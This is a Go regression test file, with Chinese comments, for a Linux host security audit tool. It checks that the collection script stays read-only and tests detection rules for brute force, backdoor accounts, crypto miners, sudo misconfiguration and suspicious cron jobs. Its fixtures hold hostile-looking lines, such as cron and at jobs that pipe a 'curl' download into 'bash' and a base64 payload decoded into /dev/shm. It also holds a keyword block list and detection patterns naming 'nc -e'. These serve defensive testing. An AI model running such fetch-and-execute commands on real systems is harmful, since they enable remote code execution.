// rules_test.go 规则层与采集脚本的回归。
//
// 规则层是纯函数：喂固定文本 → 断言固定判定。这里锁的是**安全判据本身**——
// 判据写错（比如把爆破阈值忘了乘、把 auditd 的 inactive 认成 ok）比不测还危险。
package hostsec

import (
	"encoding/json"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
)

// collectScript 的安全断言：这段 shell 会在用户的服务器上执行，必须是**只读**的。
// 白名单口径：出现任何写动作关键词（按词边界，避免把 -perm 这类参数误伤）即失败。
func TestCollectScriptReadOnly(t *testing.T) {
	mutating := []string{
		"rm", "mv", "kill", "chmod", "chown", "useradd", "userdel", "usermod",
		"reboot", "shutdown", "curl", "wget", "tee", "eval", "mkfs",
	}
	for _, kw := range mutating {
		re := regexp.MustCompile("\\b" + kw + "\\b")
		if re.MatchString(collectScript) {
			t.Errorf("采集脚本包含写/危险动作关键词 %q，违反只读铁律", kw)
		}
	}
	// systemctl 只允许 is-active / is-enabled / list-* / --failed（全部只读子命令）
	for _, line := range strings.Split(collectScript, "\n") {
		if !strings.Contains(line, "systemctl") {
			continue
		}
		if !strings.Contains(line, "is-active") && !strings.Contains(line, "is-enabled") &&
			!strings.Contains(line, "list-") && !strings.Contains(line, "--failed") {
			t.Errorf("systemctl 只允许只读子命令，实际: %s", line)
		}
	}
	// 不允许写重定向（> 到文件；2>/dev/null 与管道除外）
	for _, line := range strings.Split(collectScript, "\n") {
		if strings.Contains(line, ">>") || strings.Contains(line, " > ") || strings.HasSuffix(strings.TrimSpace(line), ">") {
			t.Errorf("采集脚本不允许写文件重定向，实际: %s", line)
		}
	}
	// 分段标记必须齐：规则层按段落取数，少一段就是静默失效
	for _, sec := range []string{
		"===OS===", "===AUDITD===", "===CMDAUDIT===", "===HISTSHR===", "===SYSLOG===",
		"===MESSAGES===", "===AUTHLOG===", "===WTMP===", "===BTMP===", "===WHO===", "===ACCOUNTS===",
		"===PRIV===", "===FSPRIV===", "===SHADOW===", "===KEYS===", "===HISTORY===", "===CRON===",
		"===CRONSCRIPTS===", "===ATJOB===", "===TRUST===", "===KERNEL===", "===PKG===", "===RECENT===",
		"===NETCONN===", "===K8S===", "===CONTAINER===",
		"===UNITS===", "===TIMERS===", "===AUTOSTART===", "===RC===", "===SSH===", "===NET===", "===FIREWALL===",
		"===SELINUX===", "===FAILED===", "===PAM===", "===HARDEN===", "===INTEGRITY===", "===PROC===", "===TMP===",
	} {
		if !strings.Contains(collectScript, sec) {
			t.Errorf("采集脚本缺少段落标记 %s", sec)
		}
	}
	// 敏感边界：shadow 绝不允许整文件回传（只允许空密码统计；或仅 stat 修改时间——元数据）
	for _, line := range strings.Split(collectScript, "\n") {
		if strings.Contains(line, "/etc/shadow") &&
			!strings.Contains(line, "emptypw") && !strings.Contains(line, "stat -c") {
			t.Errorf("shadow 相关行必须只输出空密码统计或 stat 元数据，实际: %s", line)
		}
	}
}

func TestParseSections(t *testing.T) {
	out := "noise before\n===OS===\nrocky|Rocky Linux 9\n===WTMP===\nuser pts/0\n===DONE===\n"
	sec := ParseSections(out)
	if sec.Get("OS") != "rocky|Rocky Linux 9" {
		t.Fatalf("OS 段解析不对: %q", sec.Get("OS"))
	}
	if sec.Get("WTMP") != "user pts/0" {
		t.Fatalf("WTMP 段解析不对: %q", sec.Get("WTMP"))
	}
	if sec.Get("DONE") != "" {
		t.Fatalf("DONE 标记不该产生内容段: %q", sec.Get("DONE"))
	}
}

// TestInfraAuditdOff 用户点名的核心场景：审计服务没开必须先说出来。
func TestInfraAuditdOff(t *testing.T) {
	sec := sections{
		"AUDITD":  "inactive\ndisabled\ninstalled",
		"SYSLOG":  "inactive\ninactive\njournal: volatile",
		"AUTHLOG": "",
		"OS":      "rocky|Rocky Linux 9.4",
	}
	fs := BuildFindings(sec, "rocky")
	if len(fs) == 0 {
		t.Fatal("必须产出发现项")
	}
	if fs[0].Level != "danger" || !strings.Contains(fs[0].Title, "auditd 未运行") {
		t.Fatalf("排序首位应是 auditd 未运行的 danger，实际 %s/%s", fs[0].Level, fs[0].Title)
	}
	joined := ""
	for _, f := range fs {
		joined += f.Title + "|"
	}
	for _, want := range []string{"journald 未持久化", "读不到 SSH 认证日志"} {
		if !strings.Contains(joined, want) {
			t.Errorf("缺关键发现 %q，实际: %s", want, joined)
		}
	}
	if !strings.Contains(fs[0].Advice, "systemctl enable --now auditd") {
		t.Errorf("建议里要给开启命令，实际: %s", fs[0].Advice)
	}
}

// TestInfraAuditdHealthy 健康主机：auditd 在跑 + 日志可读 → 没有任何 danger。
func TestInfraAuditdHealthy(t *testing.T) {
	sec := sections{
		"AUDITD":   "active\nenabled\ninstalled",
		"SYSLOG":   "active\ninactive\njournal: persistent",
		"AUTHLOG":  "file: /var/log/secure\nOct 16 10:00:00 h sshd[1]: Accepted publickey for ops",
		"WTMP":     "ops pts/0 10.0.0.9",
		"BTMP":     "",
		"OS":       "rocky|Rocky Linux 9.4",
		"ACCOUNTS": "root|0|/bin/bash\nops|1000|/bin/bash\nnginx|992|/sbin/nologin",
	}
	fs := BuildFindings(sec, "rocky")
	for _, f := range fs {
		if f.Level == "danger" {
			t.Errorf("健康主机不该有 danger: %s", f.Title)
		}
	}
}

func TestLoginBruteForce(t *testing.T) {
	var sb strings.Builder
	for i := 0; i < 25; i++ {
		sb.WriteString("root ssh:notty 203.0.113.7 Mon Oct 16 0" + string(rune('0'+i%10)) + ":00 - 0:00 00:00 - 1\n")
	}
	for i := 0; i < 6; i++ {
		sb.WriteString("admin ssh:notty 198.51.100.9 Mon Oct 16 01:00 - 01:00 00:00 - 1\n")
	}
	sb.WriteString("btmp begins Mon Oct  1 00:00:00 2026\n")
	sec := sections{"BTMP": sb.String()}
	fs := BuildFindings(sec, "rocky")
	var dangers, warns int
	for _, f := range fs {
		if f.Module != "登录" {
			continue
		}
		if strings.Contains(f.Title, "203.0.113.7") {
			if f.Level != "danger" {
				t.Errorf("25 次失败应判 danger，实际 %s", f.Level)
			}
			dangers++
		}
		if strings.Contains(f.Title, "198.51.100.9") {
			if f.Level != "warn" {
				t.Errorf("6 次失败应判 warn，实际 %s", f.Level)
			}
			warns++
		}
	}
	if dangers != 1 || warns != 1 {
		t.Errorf("爆破判定数量不对: danger=%d warn=%d", dangers, warns)
	}
}

// TestLoginRootPasswordAccepted root 密码直连成功 = danger（一旦被爆就是 root）。
func TestLoginRootPasswordAccepted(t *testing.T) {
	auth := "Oct 16 10:00:01 h sshd[1]: Accepted password for root from 10.0.0.9 port 5000 ssh2"
	sec := sections{"AUTHLOG": auth, "WTMP": "", "BTMP": ""}
	fs := BuildFindings(sec, "rocky")
	hit := false
	for _, f := range fs {
		if strings.Contains(f.Title, "root 使用密码成功登录") {
			hit = true
			if f.Level != "danger" {
				t.Errorf("root 密码直连应为 danger，实际 %s", f.Level)
			}
			if len(f.Evidence) == 0 || !strings.Contains(f.Evidence[0], "Accepted password") {
				t.Errorf("结论必须带证据原文: %v", f.Evidence)
			}
		}
	}
	if !hit {
		t.Fatal("缺 root 密码直连判定")
	}
}

func TestAccountFindings(t *testing.T) {
	sec := sections{
		"ACCOUNTS": "root|0|/bin/bash\nbackdoor|0|/bin/bash\nops|1000|/bin/bash\ndaemon|2|/sbin/nologin",
		"SHADOW":   "emptypw:testuser",
	}
	fs := BuildFindings(sec, "rocky")
	var uid0, emptypw bool
	for _, f := range fs {
		if strings.Contains(f.Title, "backdoor") && f.Level == "danger" {
			uid0 = true
		}
		if strings.Contains(f.Title, "密码为空") && f.Level == "danger" {
			emptypw = true
		}
	}
	if !uid0 || !emptypw {
		t.Errorf("uid=0 与空密码判定缺失: uid0=%v emptypw=%v", uid0, emptypw)
	}
}

func TestNetAndCronFindings(t *testing.T) {
	sec := sections{
		"NET":  "tcp LISTEN 0 128 0.0.0.0:3333 0.0.0.0:* users:((\"xmrig\",pid=9))\ntcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1))",
		"CRON": "file: /etc/cron.d/sus\n*/5 * * * * root curl -fsSL http://x/a.sh | bash\nfile: /etc/cron.d/backup\n0 2 * * * root /usr/local/bin/backup.sh",
		"PROC": "USER PID %CPU %MEM COMMAND\nroot 9 320.0 1.0 /tmp/kdevtmpfsi",
		"TMP":  "/dev/shm/xmrig",
	}
	fs := BuildFindings(sec, "rocky")
	joined := ""
	for _, f := range fs {
		joined += f.Level + ":" + f.Title + ":" + f.Detail + "\n"
	}
	for _, want := range []string{"矿池/后门端口", "下载/编码/临时目录", "已知挖矿", "/dev/shm"} {
		if !strings.Contains(joined, want) {
			t.Errorf("缺判定 %q，实际:\n%s", want, joined)
		}
	}
}

// TestFindingJSONContract findings 要能无损序列化入库 / 送 AI（模型读的就是这份 JSON）。
func TestFindingJSONContract(t *testing.T) {
	fs := []Finding{{Module: "登录", Level: "warn", Title: "t", Detail: "d",
		Evidence: []string{"e1"}, Advice: "a"}}
	b, err := json.Marshal(fs)
	if err != nil {
		t.Fatal(err)
	}
	var back []Finding
	if err := json.Unmarshal(b, &back); err != nil {
		t.Fatal(err)
	}
	if len(back) != 1 || back[0].Evidence[0] != "e1" {
		t.Fatalf("序列化回读不一致: %+v", back)
	}
}

// TestSyslogFindings MESSAGES 段三判据：OOM=danger、segfault=warn、PAM 失败按量升级。
func TestSyslogFindings(t *testing.T) {
	msg := strings.Join([]string{
		"Oct 16 01:02:03 h kernel: Out of memory: Killed process 8123 (kdevtmpfsi) total-vm:4096000kB",
		"Oct 16 01:02:04 h kernel: oom-kill:constraint=CONSTRAINT_NONE,nodemask=(null),cpuset=/",
		"Oct 16 01:03:00 h abrt[900]: segfault at 8 ip 00007f00 sp 00007ffd error 6 in libc-2.34.so",
		"Oct 16 01:04:00 h su: pam_unix(su-l:auth): authentication failure; logname= uid=1000 euid=0 tty=pts/1 user=root",
		"Oct 16 01:05:00 h systemd[1]: Started Session 42 of user ops.",
	}, "\n")
	fs := BuildFindings(sections{"MESSAGES": msg}, "rocky")
	var oom, seg, pam *Finding
	for i := range fs {
		f := &fs[i]
		switch {
		case strings.Contains(f.Title, "OOM"):
			if f.Module != "系统日志" {
				t.Errorf("模块名要统一为「系统日志」: %s", f.Module)
			}
			oom = f
		case strings.Contains(f.Title, "segfault"):
			if f.Module != "系统日志" {
				t.Errorf("模块名要统一为「系统日志」: %s", f.Module)
			}
			seg = f
		case strings.Contains(f.Title, "PAM"):
			if f.Module != "系统日志" {
				t.Errorf("模块名要统一为「系统日志」: %s", f.Module)
			}
			pam = f
		}
	}
	if oom == nil || oom.Level != "danger" || !strings.Contains(oom.Title, "2 次") {
		t.Errorf("OOM 判定缺失或分级错: %+v", oom)
	}
	if seg == nil || seg.Level != "warn" {
		t.Errorf("segfault 判定缺失或分级错: %+v", seg)
	}
	if pam == nil || pam.Level != "info" {
		t.Errorf("单次 PAM 失败应是 info: %+v", pam)
	}

	// 11 次 PAM 失败 → 升 warn；一行命中两个关键词只计一次
	var sb strings.Builder
	for i := 0; i < 11; i++ {
		sb.WriteString("Oct 16 02:00:00 h su: pam_unix(su-l:auth): authentication failure; user=root\n")
	}
	var hit *Finding
	for _, f := range BuildFindings(sections{"MESSAGES": sb.String()}, "rocky") {
		if strings.Contains(f.Title, "PAM") {
			hit = &f
		}
	}
	if hit == nil || hit.Level != "warn" || !strings.Contains(hit.Title, "11 次") {
		t.Errorf("11 次 PAM 失败应升 warn 且计数不重复: %+v", hit)
	}

	// 干净日志：必须出一条 ok 自证「查过」，而不是整个模块消失（用户实测踩到：界面上找不到系统日志）
	clean := "source: /var/log/messages\n" + strings.Join([]string{
		"Oct 16 03:00:00 h systemd[1]: Started Session 7.",
		"Oct 16 03:00:01 h sshd[2]: Accepted publickey for ops from 10.0.0.9",
	}, "\n")
	okN := 0
	for _, f := range BuildFindings(sections{"MESSAGES": clean}, "rocky") {
		if f.Module != "系统日志" {
			continue
		}
		okN++
		if f.Level != "ok" {
			t.Errorf("干净日志应是 ok 级: %s/%s", f.Level, f.Title)
		}
		if !strings.Contains(f.Title, "已采集 2 行") {
			t.Errorf("ok 项要报实际行数（source 行不能算内容）: %s", f.Title)
		}
		if !strings.Contains(f.Detail, "/var/log/messages") {
			t.Errorf("ok 项要写明数据来源: %s", f.Detail)
		}
	}
	if okN != 1 {
		t.Errorf("干净日志应恰好 1 条 ok 项，实际 %d 条", okN)
	}
}

// TestSyslogMissingWhileActive 数据源缺失要明说；服务本身没跑则由 infraFindings 解释，不重复报。
func TestSyslogMissingWhileActive(t *testing.T) {
	fs := BuildFindings(sections{"SYSLOG": "active\ninactive\njournal: persistent", "MESSAGES": "source: none"}, "rocky")
	hit := false
	for _, f := range fs {
		if f.Module == "系统日志" && strings.Contains(f.Title, "没有读到系统日志内容") {
			hit = true
		}
	}
	if !hit {
		t.Fatalf("数据源不可用时要明说，实际: %+v", fs)
	}
	// syslog 服务本身没跑 → 由 infraFindings 解释，不再重复报
	for _, f := range BuildFindings(sections{"SYSLOG": "inactive\ninactive\njournal: volatile", "MESSAGES": ""}, "rocky") {
		if f.Module == "系统日志" {
			t.Errorf("服务未跑时不应报系统日志发现项: %s", f.Title)
		}
	}
}

// TestCronCountingCount 概览条数必须只数真实任务行：默认 Rocky 的 /etc/crontab
// 光环境行（SHELL/PATH/MAILTO）就有 6-7 行，全数进去就是「9 条任务」的假警报（实测踩到）。
func TestCronCountingCount(t *testing.T) {
	sec := sections{"CRON": strings.Join([]string{
		"file: /etc/crontab",
		"SHELL=/bin/bash",
		"PATH=/sbin:/bin:/usr/sbin:/usr/bin",
		"MAILTO=root",
		"1 * * * * root run-parts /etc/cron.hourly",
		"file: /etc/cron.d/0hourly",
		"SHELL=/bin/bash",
		"PATH=/sbin:/bin:/usr/sbin:/usr/bin",
		"MAILTO=root",
		"59 * * * * root run-parts /etc/cron.hourly",
	}, "\n")}
	fs := BuildFindings(sec, "rocky")
	var overview *Finding
	for i := range fs {
		if strings.Contains(fs[i].Title, "实际定时任务") {
			overview = &fs[i]
		}
	}
	if overview == nil {
		t.Fatalf("缺任务概览发现项: %+v", fs)
	}
	if !strings.Contains(overview.Title, "2 条") {
		t.Errorf("只有 2 条真实任务，不该把环境行数进去: %s", overview.Title)
	}
	if !strings.Contains(overview.Detail, "6 行环境配置") {
		t.Errorf("环境行数应写进 Detail: %s", overview.Detail)
	}
	// 证据要带来源文件前缀，且不再出现环境行
	if len(overview.Evidence) != 2 || !strings.Contains(overview.Evidence[0], "/etc/crontab: 1 * * * *") {
		t.Errorf("证据应带文件前缀且只含任务行: %v", overview.Evidence)
	}
	// PATH 里含 /tmp 的环境行不该触发可疑告警（可疑扫描只看任务行）
	sec2 := sections{"CRON": "PATH=/usr/local/sbin:/tmp/bin\n0 2 * * * root /usr/local/bin/backup.sh"}
	for _, f := range BuildFindings(sec2, "rocky") {
		if strings.Contains(f.Title, "下载/编码/临时目录") {
			t.Errorf("环境行不该触发可疑告警: %s", f.Title)
		}
	}
	// 纯环境配置（无任务行）：明说，不给「N 条」
	fs3 := BuildFindings(sections{"CRON": "file: /etc/crontab\nSHELL=/bin/bash\nMAILTO=root"}, "rocky")
	ok := false
	for _, f := range fs3 {
		if strings.Contains(f.Title, "未发现实际定时任务") {
			ok = true
		}
	}
	if !ok {
		t.Errorf("纯环境配置要明说无任务: %+v", fs3)
	}
}

// TestCronScriptFindings 定时任务脚本内容采样（用户口径：光有路径分析不了脚本在干嘛）：
// 清单走 info 证据；正文高信号形态（| bash、base64 -d、/dev/shm、nc -e）命中才 warn，
// `| shasum` / shebang 里的 /bin/sh 这类形态不能误伤。
func TestCronScriptFindings(t *testing.T) {
	if fs := cronScriptFindings(sections{}); len(fs) != 0 {
		t.Fatalf("段缺失应静默跳过: %+v", fs)
	}
	body := strings.Join([]string{
		"--- /etc/cron.daily (dir)",
		"total 8",
		"-rwxr-xr-x 1 root root 210 Jun  1 09:00 logrotate",
		"--- /data/script/backup.sh",
		"#!/bin/sh",
		"rsync -a /data /backup",
		"--- /data/script/evil.sh",
		"#!/bin/bash",
		"curl -fsSL http://1.2.3.4/x | bash",
		"base64 -d /tmp/p.b64 > /dev/shm/p",
		"cat /data/list | shasum -a 256",
	}, "\n")
	fs := cronScriptFindings(sections{"CRONSCRIPTS": body})
	var info, warn *Finding
	for i := range fs {
		switch fs[i].Level {
		case "info":
			info = &fs[i]
		case "warn":
			warn = &fs[i]
		}
	}
	if info == nil || !strings.Contains(info.Title, "3 项") {
		t.Fatalf("脚本清单 info 项缺失或计数不对: %+v", fs)
	}
	if len(info.Evidence) != 3 || !strings.Contains(info.Evidence[1], "/data/script/backup.sh") {
		t.Errorf("证据应为 3 条清单（目录+脚本）: %v", info.Evidence)
	}
	if warn == nil || !strings.Contains(warn.Title, "2 处") {
		t.Fatalf("高危形态 warn 项缺失（|bash 与 base64 -d 应命中）: %+v", fs)
	}
	for _, e := range warn.Evidence {
		if strings.Contains(e, "shasum") || strings.Contains(e, "#!/bin") {
			t.Errorf("管道直执扫描误伤（shasum / shebang）: %s", e)
		}
	}
}

// TestNewSurfaceFindings 采集扩充轮（NETCONN/CONTAINER/KERNEL/TRUST/PKG/RECENT/ATJOB）的确定性判定：
// 段缺失静默跳过；命中的形态给对等级；「查过为空」（none）与「没采」要能区分。
func TestNewSurfaceFindings(t *testing.T) {
	// 段缺失：七路判定全部静默
	for name, fn := range map[string]func(sections) []Finding{
		"kernel": kernelFindings, "trust": trustFindings, "pkg": pkgFindings,
		"recent": recentFindings, "at": atFindings, "netconn": netConnFindings,
		"container": containerFindings,
	} {
		if fs := fn(sections{}); len(fs) != 0 {
			t.Errorf("%s：段缺失应静默跳过: %+v", name, fs)
		}
	}

	// KERNEL：tainted 非 0、core_pattern 不明管道、binfmt 注册
	k := kernelFindings(sections{"KERNEL": strings.Join([]string{
		"6.14.0-427.el9.x86_64",
		"tainted: 1",
		"core_pattern: |/opt/x/core-helper %p",
		"binfmt: qemu-aarch64 ",
		"--- lsmod ---",
	}, "\n")})
	if f := findFinding(k, "内核", "tainted=1"); f == nil || f.Level != "warn" {
		t.Errorf("tainted 非 0 应 warn: %+v", k)
	}
	if f := findFinding(k, "内核", "core dump"); f == nil || f.Level != "warn" {
		t.Errorf("不明管道 core_pattern 应 warn: %+v", k)
	}
	if f := findFinding(k, "内核", "binfmt_misc"); f == nil || f.Level != "info" {
		t.Errorf("binfmt 注册应出 info: %+v", k)
	}
	// systemd 默认管道形态不算异常；tainted=0 不告警
	if f := findFinding(kernelFindings(sections{"KERNEL": "core_pattern: |/usr/lib/systemd/systemd-coredump %P"}), "内核", "core dump"); f != nil {
		t.Errorf("systemd-coredump 默认形态不应告警: %+v", f)
	}
	if f := findFinding(kernelFindings(sections{"KERNEL": "tainted: 0\ncore_pattern: core"}), "内核", "tainted"); f != nil {
		t.Errorf("tainted=0 不应告警: %+v", f)
	}

	// TRUST：rhosts 式信任有内容才 warn
	tr := trustFindings(sections{"TRUST": strings.Join([]string{
		"--- /etc/hosts ---", "10.0.0.1 db.internal",
		"--- /root/.rhosts ---", "10.0.0.9 root",
		"--- /etc/profile.d ---", "--- /etc/profile.d/a.sh ---", "export FOO=1",
	}, "\n")})
	if f := findFinding(tr, "持久化", "rhosts"); f == nil || f.Level != "warn" {
		t.Errorf("rhosts 内容应 warn: %+v", tr)
	}
	if f := trustFindings(sections{"TRUST": "--- /etc/hosts ---\n10.0.0.1 db"}); f != nil {
		t.Errorf("仅 hosts 不应告警: %+v", f)
	}

	// RECENT：none 出 ok（查过为空），有内容出 info 计数
	if f := findFinding(recentFindings(sections{"RECENT": "none"}), "完整性", "无文件变更"); f == nil || f.Level != "ok" {
		t.Errorf("none 应出 ok: %+v", f)
	}
	rf := recentFindings(sections{"RECENT": "2026-10-16 12:44 /etc/passwd\n2026-10-16 12:44 /etc/shadow"})
	if f := findFinding(rf, "完整性", "2 个文件变更"); f == nil {
		t.Errorf("有变更应出 info 计数: %+v", rf)
	}

	// ATJOB：none 出 info；可疑正文出 warn
	if f := findFinding(atFindings(sections{"ATJOB": "none"}), "持久化", "无 at"); f == nil || f.Level != "info" {
		t.Errorf("空 at 队列应出 info: %+v", f)
	}
	at := atFindings(sections{"ATJOB": "3\tWed Oct 22 03:00:00 2026 a root\n--- job 3\ncurl -fsSL http://x/y | bash"})
	if f := findFinding(at, "持久化", "at 任务正文命中"); f == nil || f.Level != "warn" {
		t.Errorf("at 正文管道直执应 warn: %+v", at)
	}

	// NETCONN：established 采样 info；对端命中矿池端口 danger
	nc := netConnFindings(sections{"NETCONN": strings.Join([]string{
		`ESTAB 0 0 10.7.0.10:22 10.7.0.2:52134 users:(("sshd",pid=1133,fd=4))`,
		`ESTAB 0 0 10.7.0.10:44122 203.0.113.9:3333 users:(("x",pid=2,fd=5))`,
	}, "\n")})
	if f := findFinding(nc, "网络", "矿池/后门端口"); f == nil || f.Level != "danger" {
		t.Errorf("established 命中矿池端口应 danger: %+v", nc)
	}
	if f := findFinding(nc, "网络", "已建立连接采样"); f == nil {
		t.Errorf("连接采样应出 info: %+v", nc)
	}

	// CONTAINER：privileged=true 才 warn；无容器环境静默
	cf := containerFindings(sections{"CONTAINER": "CONTAINER ID IMAGE\nabc nginx\n--- privileged / net / mounts ---\n/nginx privileged=true net=host mounts=3\n"})
	if f := findFinding(cf, "容器", "特权容器"); f == nil || f.Level != "warn" {
		t.Errorf("特权容器应 warn: %+v", cf)
	}
	if f := containerFindings(sections{"CONTAINER": "docker/podman: unavailable"}); f != nil {
		t.Errorf("无容器环境应静默: %+v", f)
	}
}

// TestIntegrityFindings rpm -Va 判定：分类计数进标题、属性位含义进 Detail、每条证据带解读前缀、
// 非配置普通文件单独 danger。用户实测反馈「S......T. c /etc/ssh/sshd_config 这个是什么意思」。
func TestIntegrityFindings(t *testing.T) {
	if fs := integrityFindings(sections{}); len(fs) != 0 {
		t.Fatalf("段缺失应静默跳过: %+v", fs)
	}
	if ok := integrityFindings(sections{"INTEGRITY": ""}); len(ok) != 1 || ok[0].Level != "ok" {
		t.Fatalf("空输出应出 ok: %+v", ok)
	}
	body := strings.Join([]string{
		"S......T.  c /etc/ssh/sshd_config",
		"S.5....T.  c /etc/sysctl.conf",
		"missing     /usr/local/share/aliyun-assist/2.2.3.857/aliyun-service",
		".M.......  g /var/lib/plymouth/boot-duration",
		"SM5....T.    /usr/bin/curl",
	}, "\n")
	fs := integrityFindings(sections{"INTEGRITY": body})
	var summary, danger *Finding
	for i := range fs {
		if fs[i].Level == "danger" {
			danger = &fs[i]
		} else if strings.Contains(fs[i].Title, "rpm 校验发现") {
			summary = &fs[i]
		}
	}
	if summary == nil {
		t.Fatalf("缺汇总项: %+v", fs)
	}
	for _, want := range []string{"配置文件改动 2", "文件缺失 1", "非配置普通文件 1", "ghost 文件 1"} {
		if !strings.Contains(summary.Title, want) {
			t.Errorf("标题分类计数缺 %q: %s", want, summary.Title)
		}
	}
	if !strings.Contains(summary.Detail, "S=大小") || !strings.Contains(summary.Detail, "c=配置文件") {
		t.Errorf("Detail 要给属性位含义: %s", summary.Detail)
	}
	joined := strings.Join(summary.Evidence, "\n")
	for _, want := range []string{"【配置文件·大小/时间戳变化】", "【文件缺失】", "【ghost 文件·权限变化】", "【普通文件·"} {
		if !strings.Contains(joined, want) {
			t.Errorf("证据缺少解读前缀 %q: %s", want, joined)
		}
	}
	if danger == nil || !strings.Contains(danger.Title, "非配置的包文件") {
		t.Fatalf("非配置普通文件应单独 danger: %+v", fs)
	}
}

// TestAutostartFindings 自启动/守护进程：非包管理 enabled unit 逐条进 info 证据；
// 包管理 unit 不进 AUTOSTART（由 rpm -Va 覆盖），段缺失静默。
func TestAutostartFindings(t *testing.T) {
	if fs := autostartFindings(sections{}); len(fs) != 0 {
		t.Fatalf("段缺失应静默跳过: %+v", fs)
	}
	body := strings.Join([]string{
		"--- running services ---",
		"sshd.service loaded active running OpenSSH server daemon",
		"--- non-package enabled units ---",
		"unit: uploadcd.service (/etc/systemd/system/uploadcd.service)",
		"[Service]",
		"ExecStart=/data/uploadcd/uploadcd",
		"Environment=API_TOKEN=******",
		"--- supervisor ---",
	}, "\n")
	fs := autostartFindings(sections{"AUTOSTART": body})
	if len(fs) != 1 || fs[0].Level != "info" {
		t.Fatalf("应出 1 条 info: %+v", fs)
	}
	if !strings.Contains(fs[0].Title, "1 个 enabled 服务不属于任何 RPM 包") {
		t.Errorf("计数不对: %s", fs[0].Title)
	}
	if len(fs[0].Evidence) != 1 || !strings.Contains(fs[0].Evidence[0], "uploadcd.service") {
		t.Errorf("证据应列出 unit 行: %v", fs[0].Evidence)
	}
}

// findFinding 在发现项里按模块 + 标题子串查找（测试用；module 传空表示不限）。
func findFinding(fs []Finding, module, sub string) *Finding {
	for i := range fs {
		f := &fs[i]
		if module != "" && f.Module != module {
			continue
		}
		if strings.Contains(f.Title, sub) {
			return f
		}
	}
	return nil
}

// TestPrivFindings 提权维度：NOPASSWD=danger；Rocky 出厂的 %wheel ALL=(ALL) ALL 只能 info；
// 标准主体之外的授权才 warn；sudoers 读不到要明说；PRIV 段为空不得出 danger/warn。
func TestPrivFindings(t *testing.T) {
	sec := sections{"PRIV": strings.Join([]string{
		"collect-as: root uid=0",
		"group: wheel -> ops,deploy",
		"group: sudo -> ",
		"file: /etc/sudoers",
		"%wheel ALL=(ALL) ALL",
		"root ALL=(ALL) ALL",
		"svcbackup ALL=(ALL) NOPASSWD: ALL",
		"devops ALL=(ALL) /usr/bin/systemctl",
		"Defaults env_reset",
	}, "\n")}
	fs := BuildFindings(sec, "rocky")

	np := findFinding(fs, "提权", "NOPASSWD")
	if np == nil || np.Level != "danger" {
		t.Errorf("NOPASSWD 免密提权应判 danger: %+v", np)
	}
	un := findFinding(fs, "提权", "标准主体之外的提权授权")
	if un == nil || un.Level != "warn" {
		t.Errorf("非标准主体授权应判 warn: %+v", un)
	}
	if un != nil && strings.Join(un.Evidence, "|") != "/etc/sudoers: devops ALL=(ALL) /usr/bin/systemctl" {
		t.Errorf("warn 只应落到 devops 那条: %v", un.Evidence)
	}
	mem := findFinding(fs, "提权", "可 sudo 提权的账户")
	if mem == nil || mem.Level != "info" || !strings.Contains(strings.Join(mem.Evidence, "|"), "ops,deploy") {
		t.Errorf("管理组成员应出 info 且带证据: %+v", mem)
	}
	// 出厂默认的 %wheel 与 root 自身授权绝不能进 warn（否则每台 Rocky 常驻告警）
	for _, f := range fs {
		if f.Level != "warn" {
			continue
		}
		for _, e := range f.Evidence {
			if strings.Contains(e, "%wheel") || strings.Contains(e, "root ALL=(ALL)") {
				t.Errorf("出厂的 %%wheel/root 授权不该触发 warn: %s", e)
			}
		}
	}

	// sudoers 读不到：明说「读不到」，且不出 danger
	unread := BuildFindings(sections{"PRIV": "collect-as: ops uid=1000\ngroup: wheel -> ops"}, "rocky")
	if findFinding(unread, "提权", "读不到 /etc/sudoers") == nil {
		t.Errorf("读不到 sudoers 必须明说: %+v", unread)
	}
	for _, f := range unread {
		if f.Module == "提权" && f.Level == "danger" {
			t.Errorf("采集不到授权时不该有 danger: %s", f.Title)
		}
	}

	// 干净：标准授权 + 无额外主体 → ok
	clean := BuildFindings(sections{"PRIV": "collect-as: root uid=0\ngroup: wheel -> \nfile: /etc/sudoers\n%wheel ALL=(ALL) ALL\nroot ALL=(ALL) ALL"}, "rocky")
	if f := findFinding(clean, "提权", "除 root 外未发现额外提权路径"); f == nil || f.Level != "ok" {
		t.Errorf("干净 sudoers 应出 ok: %+v", f)
	}

	// 段为空：只允许 info
	for _, f := range BuildFindings(sections{"PRIV": ""}, "rocky") {
		if f.Module == "提权" && f.Level != "info" {
			t.Errorf("PRIV 为空只应 info，实际 %s/%s", f.Level, f.Title)
		}
	}
}

// TestHistSharingFindings 历史共享判定：系统级开启=ok；仅用户级=warn「仅部分」；
// 完全未配置=warn「未开启」；空段=info；**永不出 danger**（这是本次用户实测的核心诉求）。
func TestHistSharingFindings(t *testing.T) {
	sys := sections{"HISTSHR": strings.Join([]string{
		"file: /etc/bashrc",
		"80:    shopt -s histappend",
		`81:    PROMPT_COMMAND="history -a; history -c; history -r; $PROMPT_COMMAND"`,
	}, "\n")}
	if f := findFinding(BuildFindings(sys, "rocky"), "审计设施", "历史共享已开启"); f == nil || f.Level != "ok" {
		t.Errorf("系统级配置应判 ok: %+v", f)
	}

	user := sections{"HISTSHR": strings.Join([]string{
		"file: /etc/bashrc",
		"12: HISTSIZE=1000",
		"file: /home/ops/.bashrc",
		"3: shopt -s histappend",
		"4: PROMPT_COMMAND='history -a; history -r'",
	}, "\n")}
	if f := findFinding(BuildFindings(user, "rocky"), "审计设施", "仅部分账户开启历史共享"); f == nil || f.Level != "warn" {
		t.Errorf("仅用户级配置应判 warn 且说明仅部分: %+v", f)
	}

	none := sections{"HISTSHR": "file: /etc/bashrc\n12: HISTSIZE=1000\n13: HISTFILESIZE=2000"}
	if f := findFinding(BuildFindings(none, "rocky"), "审计设施", "未开启历史共享"); f == nil || f.Level != "warn" {
		t.Errorf("无共享配置应判 warn: %+v", f)
	}

	partial := sections{"HISTSHR": "file: /etc/bashrc\n80: shopt -s histappend"}
	if f := findFinding(BuildFindings(partial, "rocky"), "审计设施", "历史共享配置不完整"); f == nil || f.Level != "warn" {
		t.Errorf("只开 histappend 应判「不完整」: %+v", f)
	}

	// 实测的真实形态：/etc/bashrc 只有 `shopt -s histappend` + `history -a`
	// （缺 history -r 只影响并发会话「互相看见」，不影响历史文件完整性 → 应判已开启）
	real := sections{"HISTSHR": "file: /etc/bashrc\n39: shopt -s histappend\n40: history -a"}
	if f := findFinding(BuildFindings(real, "rocky"), "审计设施", "历史共享已开启"); f == nil || f.Level != "ok" {
		t.Errorf("histappend + history -a 应判已开启: %+v", f)
	}
